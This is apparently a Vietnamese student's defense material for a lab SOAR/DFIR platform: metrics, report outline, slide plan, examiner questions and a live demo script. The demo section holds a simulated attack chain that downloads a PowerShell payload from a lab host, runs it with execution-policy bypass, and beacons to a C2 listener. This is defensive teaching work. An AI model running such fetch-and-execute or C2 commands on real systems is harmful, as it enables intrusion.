# Tài liệu Tổng kết, Bảo vệ Project 3 & Kịch bản Live Demo

Tài liệu này cung cấp bộ khung trình bày bảo vệ đồ án **Project 3 (Giai đoạn 1)** cho nền tảng **AutoDFIR-SOAR**, gồm bảng chỉ số định lượng tổng hợp, đề cương báo cáo 5 chương, dàn ý 12 slide bảo vệ + 6 câu hỏi phản biện và kịch bản Live Demo End-to-End.

---

## 1. Bảng Tổng hợp Chỉ số Định lượng Đã Kiểm chứng

| Nhóm chỉ số | Hạng mục đo kiểm | Kết quả Thực nghiệm | Nguồn Đối chiếu |
| :--- | :--- | :--- | :--- |
| **Quy mô Ruleset** | Suricata & Wazuh & YARA | `8` custom Suricata SID (`9000001–9000008`), `53.703+` rules (`0 failed`), `16` luật Wazuh 3 tầng (`8523` rules nạp sạch), `4` luật YARA | [local.rules](../suricata-rules/local.rules), [local_rules.xml](../wazuh-configs/rules/local_rules.xml), [rules.yar](../dfir-server/yara-rules/rules.yar) |
| **Phân tách Mạng** | Firewall pfSense VLAN 10 -> VLAN 99 | Cổng `1514`, `8000` mở (`True`); `22`, `443` bị chặn (`False`); khớp `12/12` cảnh báo SPAN -> Wazuh | [evidence/network_span/](../evidence/network_span/) |
| **Phát hiện (GĐ 3)** | Detection Rate (6 kịch bản tấn công) | **`6/6 = 100%`** (`8/8` Suricata SID đã kiểm chứng qua GĐ 2–3) | [evaluation_report.md](evaluation_report.md) |
| **Lọc nhiễu NIDS** | Rule `100219` (`level 0`) | Triệt **`10/10`** ET INFO trùng (`2033355`, `2071744`), giảm **`24.4%`** tổng alert NIDS (`10/41`) và **`66.7%`** ET Open | [eve_m5.jsonl](../evidence/evaluation/eve_m5.jsonl), [wazuh_m5.jsonl](../evidence/evaluation/wazuh_m5.jsonl) |
| **Chống Cô lập Nhầm** | Benign Baseline (`10` vòng, `13m09s`) | NIDS FPR = **`0%`** (`0/41`); False Containment = **`0%`** (`0` AR); Containment Precision = **`2/2 = 100%`** | [evaluation_report.md](evaluation_report.md) |
| **Độ trễ Đường ống** | `Suricata -> Wazuh` (`31` mẫu) | Min **`21 ms`**, Avg **`625 ms`**, Max **`1.659 ms`** | [eval_metrics.py](scripts/eval_metrics.py) |
| **MTTR Phản ứng** | `100100` (`PID 5316`) & `100300` (`PID 1364`) | `MTTD + Dispatch`: **`1.05 s`**; `Time-to-Contain`: **`~2.5 s`**; `Alert -> Custody + YARA + Telegram`: **`23.83 s`** (`24.86 s` / `22.80 s`) | [custody 095329](../evidence/evaluation/custody_Case_WIN10-VICTIM_20261213_095329_2417fd.json), [custody 101120](../evidence/evaluation/custody_Case_WIN10-VICTIM_20261213_101120_e6fef0.json) |
| **Pháp chứng & Custody** | Toàn vẹn chứng cứ & YARA | **`2/2` (`100%`) `SHA-256 VERIFIED`**, trung bình `224.51 MiB` `.dmp` / `80.13 MiB` `.zip` (`29` files/case), Telegram `sent` | [evaluation_report.md](evaluation_report.md) |
| **Đối chứng Tinh chỉnh & YARA** | GĐ 4: `rules.yar`, `100101`, `9000003 rev:2` | YARA **`0/4`** FP trên `clean_ps.dmp` (`231.7 MB`); `100101`: **`10/10 -> 0/10`** (`-100%` FP); `9000003 rev:2`: **`0`** FP ngoài / **`8/8`** TP nội bộ | [evidence/tuning_validation/](../evidence/tuning_validation/) |
| **Kill Chain & Fallback** | GĐ 4: `100300` (no marker) & `< 200 ms` `100100` | `PID 8888` khớp **2/2** rule hành vi (không marker, `22.72 s`, `VERIFIED`); fallback `PROCESS_EXITED` **`2.00–2.30 s`** (`26` tệp, `VERIFIED`, `sent`) | [evidence/tuning_validation/](../evidence/tuning_validation/) |
| **Tài nguyên Lab** | `Ubuntu 5 GB` + `Win10 4 GB` + `pfSense 1.5 GB` | RAM `3.0 GiB / 4.8 GiB`, Swap `256 KiB / 2.0 GiB`, Suricata peak `552.0 MiB`, `5/5` dịch vụ `active` | [resources_m5.txt](../evidence/evaluation/resources_m5.txt) |

---

## 2. Đề cương Báo cáo Tổng kết Project 3 (5 Chương)

| Chương | Nội dung trọng tâm | Tài liệu & Bằng chứng Tham chiếu |
| :---: | :--- | :--- |
| **Chương 1: Mở đầu & Bài toán** | Khoảng trống MTTR ở SOC truyền thống và rủi ro mất bằng chứng RAM (Fileless/PowerShell); mục tiêu 2 giai đoạn; phạm vi Project 3. | [README.md](../README.md) |
| **Chương 2: Thiết kế Hạ tầng & Phân tách Mạng** | Mô hình 3 VM (`pfSense`, `Ubuntu-Wazuh-SOC`, `WIN10-VICTIM`), phân vùng VLAN 10/99, Bridge SPAN `enp0s8`, Firewall ACL và kênh OOBM. | [01_network_vlan_topology.svg](diagrams/01_network_vlan_topology.svg), [deployment_guide.md](deployment_guide.md) |
| **Chương 3: Phát hiện Hành vi 3 Tầng & Tương quan** | Bộ 8 luật Suricata MITRE ATT&CK; kiến trúc 3 tầng Wazuh (`1001xx`, `1002xx` + `100219`, `100300` `<global_frequency />`) và cơ chế chống self-loop. | [02_detection_correlation_pipeline.svg](diagrams/02_detection_correlation_pipeline.svg), [ruleset_architecture.md](ruleset_architecture.md) |
| **Chương 4: Tự động hóa SOAR & Live DFIR** | Cơ chế Active Response qua `STDIN`, Selective Containment (`netsh`), `procdump64` + 29 artifacts, `.zip` + `SHA-256`, `dfir_receiver.py` + YARA + Telegram. | [03_soar_dfir_architecture.svg](diagrams/03_soar_dfir_architecture.svg), [04_soar_dfir_sequence.svg](diagrams/04_soar_dfir_sequence.svg), [dfir-triage.ps1](../endpoint-dfir/scripts/dfir-triage.ps1), [dfir_receiver.py](../dfir-server/dfir_receiver.py) |
| **Chương 5: Thực nghiệm, Đánh giá & Hướng phát triển** | Kết quả kiểm thử 3 giai đoạn (`12/12` NIDS, `6/6` Detection, `0%` FPR & cô lập nhầm, MTTR `23.83 s`), hạn chế và lộ trình GĐ 2 (`WinPmem` + `Volatility 3`). | [test_methodology.md](test_methodology.md), [evaluation_report.md](evaluation_report.md), [eval_metrics.py](scripts/eval_metrics.py) |

---

## 3. Dàn ý Slide Bảo vệ (12 Slide — 10–12 phút) & Câu hỏi Phản biện

### 3.1. Cấu trúc 12 Slide

| Slide | Tiêu đề | Nội dung & Hình ảnh / Số liệu Chèn vào |
| :---: | :--- | :--- |
| 1 | **Trang bìa** | Tên đề tài `AutoDFIR-SOAR`, thông tin tác giả & giảng viên hướng dẫn (SoICT - ĐHBKHN) |
| 2 | **Bài toán & Động lực** | Khoảng trống MTTR và rủi ro mất bằng chứng RAM trước Fileless Malware / LOLBins |
| 3 | **Mục tiêu & Lộ trình 2 Giai đoạn** | GĐ 1 Project 3 (End-to-End MVP + Process Dump) -> GĐ 2 ĐATN (`WinPmem` Full RAM + Python `Volatility 3`) |
| 4 | **Kiến trúc Hạ tầng 3 VM & VLAN/SPAN** | Chèn [01_network_vlan_topology.svg](diagrams/01_network_vlan_topology.svg); nhấn mạnh Firewall ACL & OOBM |
| 5 | **Kiến trúc Phát hiện 3 Tầng** | Chèn [02_detection_correlation_pipeline.svg](diagrams/02_detection_correlation_pipeline.svg); 8 Suricata SID + 16 Wazuh rules (`<global_frequency />`) |
| 6 | **Luồng SOAR & Live DFIR Khép kín** | Chèn [03_soar_dfir_architecture.svg](diagrams/03_soar_dfir_architecture.svg) & [04_soar_dfir_sequence.svg](diagrams/04_soar_dfir_sequence.svg) |
| 7 | **Ngăn xếp Công nghệ Triển khai** | Sysmon64, Wazuh 4.14, Suricata 8.0.8 (`detect.profile: low`), `procdump64`, FastAPI + YARA + Telegram |
| 8 | **Thiết kế Thực nghiệm 4 Giai đoạn** | Smoke Test `100100`, VLAN/SPAN, 6 kịch bản tấn công (gồm Atomic Red Team) + 10 vòng Benign, tinh chỉnh GĐ 4 (`0%` YARA FP, Kill Chain, Fallback) |
| 9 | **Kết quả 1: Detection Rate & Đối chứng Tinh chỉnh** | `6/6 = 100%` phát hiện; `100219` giảm `24.4%` alert NIDS; `100101` `10/10 -> 0/10` (`-100%` FP); `9000003 rev:2` `0` FP ngoài / `8/8` TP nội bộ |
| 10 | **Kết quả 2: MTTR, YARA 0% FP & Fallback** | `Alert->Custody 23.83 s` (Kill Chain `22.72 s`), `0/4` YARA FP trên `clean_ps.dmp`, fallback `< 200 ms` `2.00–2.30 s` (`26` tệp `VERIFIED`), Ubuntu `3.0/4.8 GiB` RAM |
| 11 | **Khó khăn Kỹ thuật & Ranh giới Kiến trúc** | `<global_frequency />` giới hạn lab 1 nạn nhân (cần OpenSearch Monitor / Shuffle `data.src_ip == agent.ip` cho đa máy trạm), `TimeoutStartSec=300`, C2 HTTPS `443` |
| 12 | **Demo & Kế hoạch Giai đoạn 2 (ĐATN)** | Chạy Demo End-to-End và giới thiệu kiến trúc nâng cấp `WinPmem` + `Volatility 3` + Risk Scoring |

### 3.2. Sáu Câu hỏi Phản biện Dự kiến

1. **Tại sao không ngắt hẳn card mạng (`Disable-NetAdapter`) khi cô lập mà phải dùng `netsh advfirewall` mở cổng `1514/1515/8000`?**
   - Ngắt card mạng làm đứt kết nối quản trị của Wazuh Agent và chặn đường truyền file memory dump (~`80 MiB` `.zip`) về DFIR Server. **Selective Containment** vừa khóa toàn bộ C2/lây lan (`ping 8.8.8.8` -> `General failure`), vừa giữ kênh hẹp duy nhất tới `192.168.99.10` để hoàn tất pháp chứng số.
2. **Tại sao Project 3 dùng `procdump64.exe` theo `PID` thay vì dump toàn bộ RAM, và nếu tiến trình thoát trước khi dump thì sao?**
   - GĐ 1 tập trung chứng minh tính khả thi và độ trễ của vòng khép kín SOAR + Chain of Custody trong tài nguyên Lab (`~225 MiB` `.dmp`, upload trong `~24 giây`). Với tiến trình sống ngắn (`< 200 ms`), GĐ 4 đã kiểm chứng thực tế trên `PID 8364` và `PID 2328`: `dfir-triage.ps1` ghi rõ trạng thái `PROCESS_EXITED`, không làm gián đoạn pipeline và vẫn bàn giao đủ `26` tệp hiện vật (`SHA-256 VERIFIED`, Telegram `sent`) trong `2.00–2.30 s`. Thu thập Full RAM (`WinPmem`) kết hợp `Volatility 3` là nội dung trọng tâm của GĐ 2 (ĐATN).
3. **Khó khăn kỹ thuật lớn nhất khi viết Cross-Correlation trên Wazuh là gì?**
   - Từ Wazuh 3.11+, `<if_matched_group>` mặc định chỉ gom sự kiện trong cùng một `agent.id`, trong khi Suricata đi vào `agent 000` còn Sysmon đi từ `agent 001`. Việc bổ sung `<global_frequency />` cho phép `wazuh-analysisd` tương quan chéo liên-Agent trong cửa sổ `60 giây`.
4. **Trong Benign Baseline ban đầu xuất hiện `10` cảnh báo `100101` với `curl.exe` — hệ thống xử lý và tinh chỉnh ra sao?**
   - Trước hết, `100101` dừng ở `level 7` (không gắn AR trực tiếp) nên `False Containment = 0%`. Sau đó ở GĐ 4, `Rule 100101` được thu hẹp chỉ khớp cờ staging hoặc tải IPv4 trần / phần mở rộng nguy hiểm sau `http(s)://`, và `SID 9000003 rev:2` giới hạn đích `$HOME_NET`. Kiểm chứng đối chứng giảm `100101` từ `10/10 -> 0/10` (`-100%` FP) và giữ `8/8` TP nội bộ trên `9000003`.
5. **Làm thế nào chứng minh bộ luật YARA không bị khớp giả do chuỗi có sẵn trong `powershell.exe` / Windows DLL?**
   - Đã kiểm chứng thực nghiệm trên file dump thật `clean_ps.dmp` (`231.7 MB`) qua 2 vòng tinh chỉnh: (1) gỡ chuỗi CLR mặc định (`Invoke-Expression`, `AmsiUtils`, `Reflection.Assembly`) và chuyển sang tổ hợp cú pháp payload thực; (2) gỡ chuỗi hệ thống gây khớp giả trên Windows 10 (`lsass.exe`, `MiniDumpWriteDump` và biến thể dính liền `comsvcs.dll,MiniDump`). Kết quả quét lại đạt **`0/4` khớp trên `clean_ps.dmp`**, đồng thời `proc_8888.dmp` (Kill Chain không marker) khớp đúng `AutoDFIR_PowerShell_Obfuscation_Memory` và `AutoDFIR_LOLBin_Staging_Memory`.
6. **`<global_frequency />` trên `Rule 100300` có rủi ro gì khi mở rộng ra nhiều máy trạm doanh nghiệp và hướng khắc phục?**
   - `<global_frequency />` an toàn trong lab 1 máy nạn nhân nhưng không kiểm tra trùng khớp IP nguồn; ở môi trường nhiều máy trạm, nó có thể ghép nhầm cảnh báo NIDS của Máy A với sự kiện Sysmon của Máy B trong cùng cửa sổ `60s`, gây cô lập nhầm thiết bị. Hướng khắc phục ở GĐ 2 là chuyển lớp tương quan ra **Wazuh Indexer Alerting (OpenSearch Monitor)** hoặc **Shuffle SOAR** để khớp tường minh theo `data.src_ip == agent.ip`.

---

## 4. Kịch bản Live Demo Thực chiến: Attacker vs. Hàng rào Phòng thủ (8–10 phút)

Kịch bản này mô phỏng song song hai góc nhìn thực tế: **Attacker Staging + C2 Beacon** ([demo_c2_sim.py](scripts/demo_c2_sim.py)) đối chiếu trực tiếp với **Hàng rào Phòng thủ AutoDFIR-SOAR** (pfSense ACL -> Suricata SPAN -> Wazuh `100300` -> Cô lập chọn lọc cắt đứt C2 -> Live DFIR `SHA-256 VERIFIED` -> YARA -> Telegram). Kịch bản **không** dùng `AUTODFIR_SMOKE_TEST_MARKER_2026`.

### 4.1. Bố trí 4 Cửa sổ & Chuẩn bị trước Giờ Demo

Khởi động 3 VM từ bộ snapshot sạch đã đồng bộ: `pfSense-FW` (`pfSense_m4_VLAN_SPAN_Ready`, Headless), `Ubuntu-Wazuh-SOC` (`Wazuh_M5_final_ready`, Headless) và `WIN10-VICTIM` (`Win10_M5_Final_Ready`).

1. **Cửa sổ 1 — Attacker Console trên `[Máy Host - Windows]`** (chạy tại `D:\AutoDFIR-SOAR`):

```powershell
python docs/scripts/demo_c2_sim.py
```

*(Tự động phục vụ payload vô hại `/payload.ps1` qua HTTP `127.0.0.1:8080` — nhìn từ VM là `10.0.2.2:8080` — đồng thời mở TCP C2 Listener tại cổng `4444` và cảnh báo mất nhịp beacon sau `7.0s`.)*

2. **Cửa sổ 2 — SOC Live Monitor trên `[Máy ảo Ubuntu-Wazuh-SOC - SSH]`** (`ssh socadmin@192.168.56.10`):

```bash
systemctl is-active wazuh-indexer wazuh-manager suricata dfir-receiver span-nic-setup
sudo /var/ossec/bin/agent_control -l
curl -s http://192.168.56.10:8000/health | python3 -m json.tool
```

Sau khi xác nhận `5/5 active`, Agent `001 Active` và `"yara_status": "loaded"`, bật luồng giám sát cảnh báo trực tiếp:

```bash
sudo tail -n 0 -F /var/ossec/logs/alerts/alerts.json | jq --unbuffered -R -r 'fromjson? | select(type=="object" and (.rule.id | test("^(1001|1002|1003|92041|92043|92052|92302)"))) | "\(.timestamp[11:19]) | L\(.rule.level) | R\(.rule.id) | A\(.agent.id) | \(.rule.description)"'
```

*(Tùy chọn mở thêm tab SSH chạy `sudo journalctl -u dfir-receiver -f -n 0` để quan sát bước xác thực `SHA-256` và quét YARA theo thời gian thực.)*

3. **Cửa sổ 3 — Victim Endpoint trên `[Máy ảo WIN10-VICTIM - VirtualBox Console]`:** Mở sẵn PowerShell Administrator.
4. **Cửa sổ 4 — Telegram Desktop / Mobile:** Mở sẵn khung chat nhận cảnh báo sự cố từ AutoDFIR Bot.

### 4.2. Trình tự Biểu diễn Trực tiếp (4 Phần)

1. **Phần 1 (1.5 phút) — Xác minh Hàng rào Phân tách Mạng pfSense ACL (`[Máy ảo WIN10-VICTIM - VirtualBox Console]`):**

```powershell
Test-NetConnection 192.168.99.10 -Port 1514 | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 8000 | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 22   | Select-Object RemotePort, TcpTestSucceeded
Test-NetConnection 192.168.99.10 -Port 443  | Select-Object RemotePort, TcpTestSucceeded
```

*(Kỳ vọng: `1514`, `8000` trả `True`; `22`, `443` trả `False`.)*

2. **Phần 2 (4 phút) — Attacker Tấn công Kill Chain 3 Bước & Hàng rào Tự động Cắt đứt C2 (`[Máy ảo WIN10-VICTIM - VirtualBox Console]`):**

```powershell
Invoke-WebRequest -Uri http://10.0.2.2:8080/payload.ps1 -OutFile C:\DFIR_Staging\payload.ps1 -UseBasicParsing
Start-Sleep -Seconds 3
powershell.exe -NoProfile -ExecutionPolicy Bypass -Command 'Invoke-WebRequest -Uri http://10.0.2.2:8080/payload.ps1 -UseBasicParsing | Out-Null; & C:\DFIR_Staging\payload.ps1'
```

Diễn biến đồng thời trên 4 cửa sổ:

| Mốc Thời gian | Attacker Console (`Host`) | Victim Console (`WIN10-VICTIM`) | SOC Live Monitor (`Ubuntu`) | Telegram / DFIR Server |
| :---: | :--- | :--- | :--- | :--- |
| **`t = 0s`** | `[STAGE] GET /payload.ps1 -> 200 OK` | Bước 1 tải `payload.ps1` | `R100201` (`T1059.001`), `R100202` (`T1105`), `R100204` (`T1071.001`) | — |
| **`t = ~3s`** | `[C2] [+] SESSION ACTIVE \| BEACON\|seq=1...` | `Beacon #1 -> C2 10.0.2.2:4444 CONNECTED`, chạy `reg add` & SYN scan nội bộ | `R100300` (`L12`, `A001`), `R92041`/`R92302` (`T1547.001`), `R100203` (`T1046`) | — |
| **`t = ~4–5s`** | Không còn beacon mới | `Beacon #2 -> BLOCKED BY SELECTIVE CONTAINMENT` | `R92052` (AR trigger), `3x R92043` (`netsh` firewall rules) | — |
| **`t = ~10s`** | `[C2] [!] HEARTBEAT LOST (>7.0s) -- C2 CHANNEL SEVERED BY DEFENSE BARRIER` | Các beacon tiếp theo tiếp tục bị chặn | — | `procdump64` hoàn tất thu thập RAM |
| **`t = ~23–28s`** | Phiên C2 hoàn toàn đứt kết nối | Hoàn tất `payload.ps1` | — | Báo cáo `SHA-256 VERIFIED`, YARA khớp `AutoDFIR_PowerShell_Obfuscation_Memory` & `AutoDFIR_LOLBin_Staging_Memory` (không có marker) |

3. **Phần 3 (1.5 phút) — Kiểm chứng Cô lập Chọn lọc & Hồ sơ Pháp chứng:**
   - Trên **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**:

```powershell
ping 8.8.8.8 -n 2
Test-NetConnection 192.168.99.10 -Port 8000 | Select-Object RemotePort, TcpTestSucceeded
```

   *(Kỳ vọng: `ping 8.8.8.8` báo `General failure`, nhưng kênh chứng cứ `192.168.99.10:8000` vẫn `True`.)*

   - Trên **`[Máy ảo Ubuntu-Wazuh-SOC - SSH]`** (dừng tail bằng `Ctrl+C` rồi xem case mới nhất):

```bash
LATEST=$(ls -td /var/dfir_evidence/Case_* | head -n 1)
cat "$LATEST/custody_metadata.json"
cat "$LATEST/extracted/triage_summary.txt"
```

4. **Phần 4 (1 phút) — Khôi phục Mạng & Dọn dẹp:**
   - Trên **`[Máy ảo WIN10-VICTIM - VirtualBox Console]`**:

```powershell
powershell.exe -ExecutionPolicy Bypass -File C:\DFIR_Tools\dfir-unisolate.ps1
Remove-Item C:\DFIR_Staging\payload.ps1 -Force -ErrorAction SilentlyContinue
ping 8.8.8.8 -n 2
```

   - Trên **`[Máy Host - Windows]`**: nhấn `Ctrl+C` tại cửa sổ `demo_c2_sim.py`.

### 4.3. Phương án Dự phòng & 4 Ảnh chụp Quan trọng cho Báo cáo / Slide

Nếu môi trường trình chiếu không đủ tài nguyên chạy đồng thời 3 VM, trình bày trực tiếp bộ 4 sơ đồ tại [docs/diagrams/README.md](diagrams/README.md), chạy `python docs/scripts/eval_metrics.py --evidence-dir evidence/evaluation` và phát video Demo dự phòng đã quay trước.

Khi quay video diễn tập, chụp lại 4 khung hình trọng tâm để nhúng vào Chương 5 báo cáo và Slide 12:

1. **Góc nhìn Attacker (`demo_c2_sim.py`):** Dòng `SESSION ACTIVE | BEACON|seq=1` chuyển sang `HEARTBEAT LOST (>7.0s)`.
2. **Góc nhìn SOC Live Monitor (`alerts.json`):** Chuỗi `100201`/`100202`/`100204` hội tụ lên `100300` (`L12`), kèm `92052` và `3x 92043`.
3. **Hồ sơ Pháp chứng (`custody_metadata.json`):** Trạng thái `SHA-256 VERIFIED` và 2 luật YARA hành vi khớp trên `proc_<PID>.dmp` (không có marker).
4. **Cảnh báo & Cô lập Chọn lọc:** Tin nhắn Telegram thực tế kèm màn hình Victim (`ping 8.8.8.8` rớt, `192.168.99.10:8000` `True`).
